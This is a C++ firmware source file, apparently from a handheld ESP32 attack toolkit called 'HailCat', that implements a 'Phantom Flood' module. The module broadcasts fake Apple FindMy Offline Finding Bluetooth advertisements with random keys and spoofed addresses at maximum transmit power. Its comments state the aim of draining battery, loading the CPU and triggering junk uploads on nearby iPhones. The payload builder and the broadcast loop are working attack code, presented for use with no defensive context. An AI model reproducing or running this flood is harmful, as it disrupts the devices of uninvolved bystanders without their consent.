// ===========================================================================
// HailCat PhantomFlood - split out of bluetooth_attacks.cpp (Stage 3, Part C).
// Body is verbatim, including the namespace wrapper.
#include "bluetooth_attacks.h"
#include "ble/ble_common.h"
#include "shared.h"
#include "touch_buttons.h"
#include "utils.h"
#include "icon.h"
#include "nrf24_config.h"
#include "spi_manager.h"
#include "wp_loot_viewer.h"
#include <BLEDevice.h>
#include <BLEAdvertising.h>
#include <SPI.h>
#include <WiFi.h>
#include <SD.h>
#include "esp_gap_ble_api.h"
#include "esp_bt_main.h"
#include "esp_bt.h"
#include "esp_wifi.h"

// ===========================================================================

// ═══════════════════════════════════════════════════════════════════════════
// PHANTOM FLOOD - Apple FindMy Offline Finding BLE Flood
// Broadcasts fake FindMy OF advertisements with random 28-byte "public keys"
// Each key is unique → iPhones process every advert as a distinct tracker
// Causes background CPU load, battery drain, junk data uploads on Apple devices
// Payload: [0x1E, 0xFF, 0x4C, 0x00, 0x12, 0x19, status, PK[6..27], hint, 0x00]
// MAC = PK[0..5] with PK[0] |= 0xC0 (BLE random static address)
//
// DRAM-lean design: no log buffer, no EQ heat array, no pointer arrays.
// All animations computed from millis(). Total static DRAM ~40 bytes.
// ═══════════════════════════════════════════════════════════════════════════

namespace PhantomFlood {

// ═══════════════════════════════════════════════════════════════════════════
// STATE VARIABLES — minimal DRAM footprint
// ═══════════════════════════════════════════════════════════════════════════

static bool initialized = false;
static volatile bool flooding = false;
static bool exitRequested = false;

static volatile uint32_t phantomCount = 0;
static volatile uint32_t rateWindowCount = 0;
static volatile uint16_t currentRate = 0;

// Last broadcast MAC for display (written by Core 0, read by Core 1)
static volatile uint8_t lastMAC[3] = {0};
static volatile uint8_t lastPK[3] = {0};

// ═══════════════════════════════════════════════════════════════════════════
// DUAL-CORE TASK MANAGEMENT
// ═══════════════════════════════════════════════════════════════════════════

static TaskHandle_t floodTaskHandle = NULL;
static volatile bool floodTaskRunning = false;

static unsigned long pfLastDisplayUpdate = 0;

// ═══════════════════════════════════════════════════════════════════════════
// HELPER: gradient color from cyan to hot pink (ratio 0.0 → 1.0)
// ═══════════════════════════════════════════════════════════════════════════

static uint16_t pfGradientColor(float ratio) {
    if (ratio > 1.0f) ratio = 1.0f;
    if (ratio < 0.0f) ratio = 0.0f;
    uint8_t r = (uint8_t)(ratio * 255);
    uint8_t g = 207 - (uint8_t)(ratio * (207 - 28));
    uint8_t b = 255 - (uint8_t)(ratio * (255 - 82));
    return tft.color565(r, g, b);
}

// ═══════════════════════════════════════════════════════════════════════════
// UI DRAWING — HailCat Visual Suite (zero-buffer, computed animations)
// ═══════════════════════════════════════════════════════════════════════════

static void pfDrawIconBar() {
    tft.drawLine(0, ICON_BAR_TOP, SCREEN_WIDTH, ICON_BAR_TOP, HALEHOUND_MAGENTA);
    tft.fillRect(0, ICON_BAR_Y, SCREEN_WIDTH, ICON_BAR_H, HALEHOUND_GUNMETAL);
    // Back icon
    tft.drawBitmap(10, ICON_BAR_Y, bitmap_icon_go_back, 16, 16, HALEHOUND_MAGENTA);
    // Toggle icon
    tft.drawBitmap(60, ICON_BAR_Y, bitmap_icon_start, 16, 16,
                   flooding ? HALEHOUND_HOTPINK : HALEHOUND_MAGENTA);
    tft.drawLine(0, ICON_BAR_BOTTOM, SCREEN_WIDTH, ICON_BAR_BOTTOM, HALEHOUND_HOTPINK);
}

static void pfDrawHeader() {
    tft.fillRect(0, 40, SCREEN_WIDTH, SCALE_Y(92) - 40, TFT_BLACK);

    // Skull watermark behind header
    tft.drawBitmap(180, 40, bitmap_icon_skull_bluetooth, 16, 16, tft.color565(0, 30, 40));

    // Title — StellaMystica 14pt with glitch effect
    drawGlitchText(SCALE_Y(60), "PHANTOM", fontStatus());

    // Status — pulsing when active
    tft.setTextSize(1);
    if (flooding) {
        bool blink = (millis() / 300) & 1;
        uint16_t statusColor = blink ? HALEHOUND_HOTPINK : tft.color565(200, 50, 100);
        tft.setTextColor(statusColor, TFT_BLACK);
        tft.setCursor(80, SCALE_Y(68));
        tft.print(">> FLOODING <<");
    } else {
        tft.setTextColor(HALEHOUND_GUNMETAL, TFT_BLACK);
        tft.setCursor(95, SCALE_Y(68));
        tft.print("- IDLE -    ");
    }

    // FindMy protocol label in double-border frame
    tft.drawRoundRect(5, SCALE_Y(74), GRAPH_PADDED_W, 16, 3, HALEHOUND_VIOLET);
    tft.drawRoundRect(6, SCALE_Y(75), GRAPH_PADDED_W - 2, 14, 2, HALEHOUND_GUNMETAL);
    tft.setTextColor(HALEHOUND_MAGENTA, TFT_BLACK);
    tft.setCursor(10, SCALE_Y(78));
    tft.print(" FindMy OF Flood");

    // Phantom count on right side
    tft.setCursor(155, SCALE_Y(78));
    tft.setTextColor(HALEHOUND_VIOLET, TFT_BLACK);
    char cBuf[16];
    snprintf(cBuf, sizeof(cBuf), "#%lu", phantomCount);
    tft.print(cBuf);

    tft.drawLine(0, SCALE_Y(92), SCREEN_WIDTH, SCALE_Y(92), HALEHOUND_HOTPINK);
}

// ═══════════════════════════════════════════════════════════════════════════
// ACTIVITY DISPLAY — Computed from millis() and counters, NO state arrays
// Shows last broadcast info + animated activity bars
// Anti-flicker: static text drawn once, only dynamic lines overwrite in-place
// ═══════════════════════════════════════════════════════════════════════════

#define PF_INFO_Y SCALE_Y(95)
#define PF_INFO_H (SCREEN_HEIGHT - 80 - PF_INFO_Y)
#define PF_BAR_Y (PF_INFO_Y + SCALE_Y(68))
#define PF_BAR_TOTAL_W (SCREEN_WIDTH - 24)
#define PF_NUM_BARS 16

static bool pfStaticDrawn = false;    // Static text drawn once flag
static bool pfLastFloodState = false; // Track state transitions

// Draw static text (only once, or on state change)
static void pfDrawStaticInfo() {
    // Clear the text area only (not EQ bars)
    tft.fillRect(0, PF_INFO_Y, SCREEN_WIDTH, PF_BAR_Y - PF_INFO_Y - 2, TFT_BLACK);

    // Subtle skull watermark
    tft.drawBitmap(112, PF_INFO_Y + 40, bitmap_icon_skull_bluetooth, 16, 16, tft.color565(0, 18, 25));

    tft.setTextSize(1);

    // Line 1: Module info (always the same)
    tft.setTextColor(HALEHOUND_MAGENTA, TFT_BLACK);
    tft.setCursor(3, PF_INFO_Y);
    tft.print("[*] FindMy Offline Finding");

    // Line 2: Attack description (always the same)
    tft.setTextColor(HALEHOUND_VIOLET, TFT_BLACK);
    tft.setCursor(3, PF_INFO_Y + 12);
    tft.print("[*] Fake tracker key flood");

    // Line 3: Status (changes on state toggle)
    if (flooding) {
        tft.setTextColor(HALEHOUND_HOTPINK, TFT_BLACK);
        tft.setCursor(3, PF_INFO_Y + 28);
        tft.print("[!] TRANSMITTING        ");
    } else {
        tft.setTextColor(HALEHOUND_GUNMETAL, TFT_BLACK);
        tft.setCursor(3, PF_INFO_Y + 28);
        tft.print("[*] Tap play to start   ");
    }

    // EQ bar frame (static)
    tft.drawRect(11, PF_BAR_Y - 1, PF_BAR_TOTAL_W + 2, 20, HALEHOUND_GUNMETAL);

    pfStaticDrawn = true;
    pfLastFloodState = flooding;
}

// Draw dynamic content only (called at 10fps)
static void pfDrawActivity() {
    // Redraw static text on first call or state change
    if (!pfStaticDrawn || (flooding != pfLastFloodState)) {
        pfDrawStaticInfo();
    }

    tft.setTextSize(1);

    if (flooding) {
        // Line 4: Last broadcast — overwrite in-place (fixed-width format, no clear needed)
        char buf[38];
        snprintf(buf, sizeof(buf), "[+] PK:%02X%02X%02X -> %02X:%02X:%02X",
                 lastPK[0], lastPK[1], lastPK[2], lastMAC[0], lastMAC[1], lastMAC[2]);
        tft.setTextColor(HALEHOUND_VIOLET, TFT_BLACK);
        tft.setCursor(3, PF_INFO_Y + 40);
        tft.print(buf);

        // Line 5: Phantoms sent — pad to fixed width to overwrite old digits
        snprintf(buf, sizeof(buf), "[+] Phantoms: %-8lu(%d/s)  ", phantomCount, currentRate);
        tft.setTextColor(HALEHOUND_MAGENTA, TFT_BLACK);
        tft.setCursor(3, PF_INFO_Y + 52);
        tft.print(buf);

        // Animated activity bars — clear each bar column individually, not whole area
        int barW = PF_BAR_TOTAL_W / PF_NUM_BARS;
        unsigned long t = millis();

        for (int i = 0; i < PF_NUM_BARS; i++) {
            int x = 12 + (i * barW);

            // Clear this bar's column
            tft.fillRect(x + 1, PF_BAR_Y, barW - 2, 18, TFT_BLACK);

            // Pseudo-random bar height from time + position
            int seed = (int)((t / 80) + i * 37) % 17;
            int barH = 4 + seed;
            if (barH > 16) barH = 16;
            int by = PF_BAR_Y + 18 - barH;

            float ratio = (float)i / (float)(PF_NUM_BARS - 1);
            uint16_t color = pfGradientColor(ratio);
            tft.fillRect(x + 1, by, barW - 2, barH, color);
        }
    } else {
        // Standby — clear dynamic text lines
        tft.fillRect(0, PF_INFO_Y + 40, SCREEN_WIDTH, 24, TFT_BLACK);

        // Standby bars (only redraw if just transitioned to idle)
        int barW = PF_BAR_TOTAL_W / PF_NUM_BARS;
        tft.fillRect(12, PF_BAR_Y, PF_BAR_TOTAL_W, 18, TFT_BLACK);
        for (int i = 0; i < PF_NUM_BARS; i++) {
            int x = 12 + (i * barW);
            int barH = 3 + (i % 3);
            tft.fillRect(x + 1, PF_BAR_Y + 18 - barH, barW - 2, barH, HALEHOUND_GUNMETAL);
        }
    }
}

// ═══════════════════════════════════════════════════════════════════════════
// SKULL ROW — 8 custom Jesse skulls, wave animation, inline references
// ═══════════════════════════════════════════════════════════════════════════

#define PF_SKULL_Y (SCREEN_HEIGHT - 48)
#define PF_SKULL_NUM 8

// PROGMEM skull icon table (pointers live in flash, not DRAM)
static const unsigned char* const pfSkulls[PF_SKULL_NUM] PROGMEM = {
    bitmap_icon_skull_wifi,
    bitmap_icon_skull_bluetooth,
    bitmap_icon_skull_jammer,
    bitmap_icon_skull_subghz,
    bitmap_icon_skull_ir,
    bitmap_icon_skull_tools,
    bitmap_icon_skull_setting,
    bitmap_icon_skull_about
};

static void pfDrawSkulls() {
    int skullStartX = 10;
    int skullSpacing = (SCREEN_WIDTH - 20) / PF_SKULL_NUM;
    int frame = (int)(millis() / 120);  // Computed frame, no state var

    for (int i = 0; i < PF_SKULL_NUM; i++) {
        int x = skullStartX + (i * skullSpacing);
        tft.fillRect(x, PF_SKULL_Y, 16, 16, TFT_BLACK);

        uint16_t color;
        if (flooding) {
            int phase = (frame + i) % 8;
            if (phase < 4) {
                color = pfGradientColor(phase / 3.0f);
            } else {
                float ratio = (phase - 4) / 3.0f;
                uint8_t r = 255 - (uint8_t)(ratio * 255);
                uint8_t g = 28 + (uint8_t)(ratio * (207 - 28));
                uint8_t b = 82 + (uint8_t)(ratio * (255 - 82));
                color = tft.color565(r, g, b);
            }
        } else {
            color = HALEHOUND_GUNMETAL;
        }

        const unsigned char* icon = (const unsigned char*)pgm_read_ptr(&pfSkulls[i]);
        tft.drawBitmap(x, PF_SKULL_Y, icon, 16, 16, color);
    }

    // TX/OFF label
    int labelX = skullStartX + (PF_SKULL_NUM * skullSpacing) + 5;
    tft.fillRect(labelX - 5, PF_SKULL_Y, 50, 16, TFT_BLACK);
    tft.setTextColor(flooding ? HALEHOUND_HOTPINK : HALEHOUND_GUNMETAL, TFT_BLACK);
    tft.setTextSize(1);
    tft.setCursor(labelX, PF_SKULL_Y + 4);
    tft.print(flooding ? "TX!" : "OFF");
}

// ═══════════════════════════════════════════════════════════════════════════
// COUNTER BAR — Gradient progress bar + rate display
// ═══════════════════════════════════════════════════════════════════════════

static void pfDrawCounter() {
    int counterY = SCREEN_HEIGHT - 30;
    tft.fillRect(0, counterY, SCREEN_WIDTH, 25, TFT_BLACK);

    int barX = 10;
    int barY = counterY + 2;
    int barW = SCALE_W(140);
    int barH = 10;

    tft.drawRoundRect(barX - 1, barY - 1, barW + 2, barH + 2, 2, HALEHOUND_MAGENTA);
    tft.fillRoundRect(barX, barY, barW, barH, 1, HALEHOUND_DARK);

    float fillPct = (currentRate > 0) ? (float)currentRate / 30.0f : 0.0f;
    if (fillPct > 1.0f) fillPct = 1.0f;
    int fillW = (int)(fillPct * barW);
    if (fillW > 0) {
        for (int px = 0; px < fillW; px++) {
            float ratio = (float)px / (float)barW;
            uint16_t c = pfGradientColor(ratio);
            tft.drawFastVLine(barX + px, barY + 1, barH - 2, c);
        }
    }

    tft.setTextSize(1);
    tft.setTextColor(HALEHOUND_BRIGHT, TFT_BLACK);
    char cntBuf[12];
    snprintf(cntBuf, sizeof(cntBuf), "%lu", phantomCount);
    tft.setCursor(barX + 4, barY + 1);
    tft.print(cntBuf);

    tft.setTextColor(flooding ? HALEHOUND_HOTPINK : HALEHOUND_GUNMETAL, TFT_BLACK);
    tft.setCursor(SCALE_X(160), counterY + 3);
    tft.printf("%d phn/s", currentRate);

    if (flooding) {
        tft.drawBitmap(SCALE_X(220), counterY + 1, bitmap_icon_skull_bluetooth, 16, 16, HALEHOUND_HOTPINK);
    }
}

// ═══════════════════════════════════════════════════════════════════════════
// FINDMY OF PAYLOAD BUILDER — Stack-only, zero heap allocation
// ═══════════════════════════════════════════════════════════════════════════

static void buildPhantomPayload(uint8_t mac[6], uint8_t payload[31]) {
    uint8_t pk[28];
    esp_fill_random(pk, 28);

    memcpy(mac, pk, 6);
    mac[0] |= 0xC0;

    payload[0]  = 0x1E;  // AD Length (30 bytes follow)
    payload[1]  = 0xFF;  // Manufacturer Specific Data
    payload[2]  = 0x4C;  // Apple Inc (low byte)
    payload[3]  = 0x00;  // Apple Inc (high byte)
    payload[4]  = 0x12;  // FindMy OF type
    payload[5]  = 0x19;  // OF data length (25 bytes)
    payload[6]  = 0x00;  // Status byte (maintained, full battery)
    memcpy(&payload[7], &pk[6], 22);
    payload[29] = pk[0] >> 6;  // Hint
    payload[30] = 0x00;        // Padding
}

// ═══════════════════════════════════════════════════════════════════════════
// BROADCAST ENGINE — Raw ESP-IDF cycle (same proven pattern as BLE Spoofer)
// stop → setRandAddr → configDataRaw → start → delay → stop
// ═══════════════════════════════════════════════════════════════════════════

static void doPhantomBroadcast() {
    esp_ble_gap_stop_advertising();

    uint8_t mac[6];
    uint8_t payload[31];
    buildPhantomPayload(mac, payload);

    esp_ble_gap_set_rand_addr(mac);
    esp_ble_gap_config_adv_data_raw(payload, 31);
    delay(1);

    // Adv params on stack — ESP-IDF copies internally
    static const esp_ble_adv_params_t advP = {
        .adv_int_min = 0x20,
        .adv_int_max = 0x20,
        .adv_type = ADV_TYPE_NONCONN_IND,
        .own_addr_type = BLE_ADDR_TYPE_RANDOM,
        .channel_map = ADV_CHNL_ALL,
        .adv_filter_policy = ADV_FILTER_ALLOW_SCAN_ANY_CON_ANY,
    };
    esp_ble_gap_start_advertising((esp_ble_adv_params_t*)&advP);

    delay(20);
    esp_ble_gap_stop_advertising();

    phantomCount++;
    rateWindowCount++;

    // Store last MAC/PK for display (volatile, lock-free)
    lastMAC[0] = mac[0]; lastMAC[1] = mac[1]; lastMAC[2] = mac[2];
    lastPK[0] = payload[7]; lastPK[1] = payload[8]; lastPK[2] = payload[9];
}

// ═══════════════════════════════════════════════════════════════════════════
// CORE 0 FLOOD TASK
// ═══════════════════════════════════════════════════════════════════════════

static void floodTxTask(void* param) {
    floodTaskRunning = true;
    unsigned long rateStart = millis();

    while (flooding) {
        doPhantomBroadcast();

        unsigned long now = millis();
        if (now - rateStart >= 1000) {
            currentRate = (uint16_t)rateWindowCount;
            rateWindowCount = 0;
            rateStart = now;
        }

        vTaskDelay(1);
    }

    floodTaskRunning = false;
    vTaskDelete(NULL);
}

static void startFloodTask() {
    if (floodTaskHandle != NULL) return;
    xTaskCreatePinnedToCore(floodTxTask, "pfFlood", 4096, NULL, 1, &floodTaskHandle, 0);
}

static void stopFloodTask() {
    flooding = false;
    if (floodTaskHandle == NULL) return;

    unsigned long start = millis();
    while (floodTaskRunning && (millis() - start < 500)) {
        delay(10);
    }

    if (floodTaskRunning) {
        vTaskDelete(floodTaskHandle);
    }

    floodTaskHandle = NULL;
    floodTaskRunning = false;
    esp_ble_gap_stop_advertising();
}

// ═══════════════════════════════════════════════════════════════════════════
// START / STOP / TOGGLE
// ═══════════════════════════════════════════════════════════════════════════

static void startFlood() {
    flooding = true;
    rateWindowCount = 0;
    pfDrawIconBar();
    pfDrawHeader();
    startFloodTask();

    #if CYD_DEBUG
    Serial.println("[PHANTOM] Started (Core 0)");
    #endif
}

static void stopFlood() {
    stopFloodTask();
    pfDrawIconBar();
    pfDrawHeader();

    #if CYD_DEBUG
    Serial.println("[PHANTOM] Stopped");
    #endif
}

static void toggleFlood() {
    if (flooding) stopFlood(); else startFlood();
}

// ═══════════════════════════════════════════════════════════════════════════
// PUBLIC FUNCTIONS
// ═══════════════════════════════════════════════════════════════════════════

void setup() {
    if (initialized) return;

    #if CYD_DEBUG
    Serial.println("[PHANTOM] Initializing Phantom Flood...");
    #endif

    tft.fillScreen(HALEHOUND_BLACK);
    drawStatusBar();

    WiFi.mode(WIFI_OFF);
    delay(200);

    releaseClassicBtMemory();
    BLEDevice::init("HailCat");
    delay(150);

    esp_ble_tx_power_set(ESP_BLE_PWR_TYPE_DEFAULT, ESP_PWR_LVL_P9);
    esp_ble_tx_power_set(ESP_BLE_PWR_TYPE_ADV, ESP_PWR_LVL_P9);

    Serial.println("[PHANTOM] BLE stack initialized, max TX power set");

    flooding = false;
    exitRequested = false;
    phantomCount = 0;
    currentRate = 0;
    rateWindowCount = 0;
    floodTaskHandle = NULL;
    floodTaskRunning = false;
    pfStaticDrawn = false;
    pfLastFloodState = false;

    pfDrawIconBar();
    pfDrawHeader();
    pfDrawActivity();
    pfDrawSkulls();
    pfDrawCounter();

    pfLastDisplayUpdate = millis();
    initialized = true;

    #if CYD_DEBUG
    Serial.println("[PHANTOM] Ready");
    #endif
}

void loop() {
    if (!initialized) return;

    touchButtonsUpdate();

    uint16_t tx, ty;
    if (getTouchPoint(&tx, &ty)) {
        if (ty >= ICON_BAR_Y && ty <= (ICON_BAR_BOTTOM + 4)) {
            waitForTouchRelease();

            if (tx >= 5 && tx <= 30) {
                if (flooding) stopFlood();
                exitRequested = true;
                return;
            }
            else if (tx >= 50 && tx <= 80) {
                toggleFlood();
                return;
            }
        }
    }

    if (buttonPressed(BTN_BACK) || buttonPressed(BTN_BOOT)) {
        if (flooding) stopFlood();
        exitRequested = true;
        return;
    }

    if (buttonPressed(BTN_SELECT)) toggleFlood();

    yield();

    if (millis() - pfLastDisplayUpdate >= 100) {
        pfDrawActivity();
        pfDrawSkulls();
        pfDrawCounter();
        pfLastDisplayUpdate = millis();
    }
}

bool isExitRequested() {
    return exitRequested;
}

void cleanup() {
    stopFloodTask();
    BLEDevice::deinit(false);

    flooding = false;
    initialized = false;
    exitRequested = false;
    pfStaticDrawn = false;

    #if CYD_DEBUG
    Serial.println("[PHANTOM] Cleanup complete");
    #endif
}

}  // namespace PhantomFlood
